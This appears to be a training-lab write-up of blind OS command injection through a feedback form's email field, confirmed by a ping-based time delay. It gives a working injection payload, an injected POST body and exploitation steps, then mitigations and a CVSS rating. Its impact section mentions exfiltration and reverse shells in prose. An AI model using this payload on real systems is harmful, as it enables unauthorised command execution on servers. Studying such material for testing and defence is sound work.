# Title: Blind OS Command Injection with Time Delays

# **Description**

The feedback submission form passes user-supplied field values into a shell command on the server. Unlike the simple case, the injected command's output is never reflected in the HTTP response — the application only returns a fixed acknowledgement page. This is **blind OS command injection**.

Without output reflection, confirmation of execution is achieved through a **time-based side channel**: by injecting a command that causes a deliberate and measurable delay (e.g., `ping -c 10 127.0.0.1` which sends 10 ICMP packets with ~1 second spacing), the attacker can confirm the injection by observing that the HTTP response takes approximately 10 seconds longer than normal to arrive.

The `||` operator is used rather than `|` because it chains commands in a way that executes the injected command regardless of the success or failure of the original one, and the trailing `||` absorbs any trailing characters the original command might append.

Execution chain on the server:

```bash
mail -s "Feedback" -a "From: x||ping -c 10 127.0.0.1||" support@site.com
# The shell sees: ... -a "From: x  →  then:  ping -c 10 127.0.0.1  →  then: (absorbs remainder)
```

# **Steps to Exploit**

1. Navigate to the **Submit feedback** page, fill in all required fields with arbitrary values, and intercept the POST request in Burp Suite.
2. Send the request to Repeater and locate the `email` parameter.
3. Replace the email value with the time-delay payload: `x||ping+-c+10+127.0.0.1||`
4. Send the request and observe the response time in Burp Repeater (displayed in the bottom-right corner).
5. A response time exceeding 10,000 ms confirms the injected `ping` command executed on the server.

# **Proof of Concept**

**Original POST body (URL-encoded):**

```
csrf=...&name=test&email=test%40test.com&subject=hello&message=hello
```

**Injected POST body:**

```
csrf=...&name=test&email=x||ping+-c+10+127.0.0.1||&subject=hello&message=hello
```

**Decoded payload logic:**

```bash
x||ping -c 10 127.0.0.1||
# x       → fails (non-existent command), so || fires the next
# ping -c 10 127.0.0.1 → executes, takes ~10 seconds
# ||      → trailing separator absorbs the rest of the original command
```

**Expected response time:** ≥ 10,000 ms (10 seconds)

**Screenshot 1 – POST request showing the URL-encoded `ping` payload in the email field:**

![Request with ping payload](<images/Blind OS command injection with time delays.png>)

**Screenshot 2 – Burp Repeater response time exceeding 10,000 ms confirming execution:**

![Repeater showing 10s+ response time](<images/Blind OS command injection with time delays-1.png>)

# **Impact**

- Confirmed arbitrary OS command execution even without output reflection.
- Time-based oracle can be used to exfiltrate data bit-by-bit (e.g., using sleep duration to encode characters).
- Out-of-band exfiltration via DNS or HTTP to an attacker-controlled server is trivially achievable from the same injection point.
- Full server compromise is feasible: reverse shell, credential theft, lateral movement.
- Hardest class of injection to detect at the application layer since the response gives no direct indication.

# **Mitigation / Remediation**

1. Do not pass any user-supplied field (including email, name, subject) to shell commands. Use a library-level email API (e.g., SMTP client) instead of invoking `mail` as a subprocess.
2. If shell invocation is unavoidable, use a safe exec API that accepts argument arrays (no shell interpolation) and strip all shell metacharacters from every input field.
3. Validate the `email` field against a strict RFC 5322 regex and reject submissions containing characters outside the expected charset (`|`, `;`, `&`, `` ` ``).
4. Implement response-time monitoring and alert on requests that take abnormally long (>5s) to detect time-delay probing.
5. Run the feedback processing worker as an isolated, minimal-privilege OS user with no network egress beyond the mail relay.

# **CVSS Score**

CVSS v3.1 Score: **9.8 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via the feedback form HTTP POST |
| Attack Complexity | Low | The time-delay technique is reliable and requires no special conditions |
| Privileges Required | None | The feedback form is accessible to unauthenticated users |
| User Interaction | None | Entirely attacker-driven |
| Scope | Unchanged | Impact confined to the server executing the feedback handler |
| Confidentiality | High | Full file system and environment access achievable via OOB exfiltration |
| Integrity | High | Arbitrary write and system modification possible post-confirmation |
| Availability | High | Attacker can exhaust system resources or terminate processes |
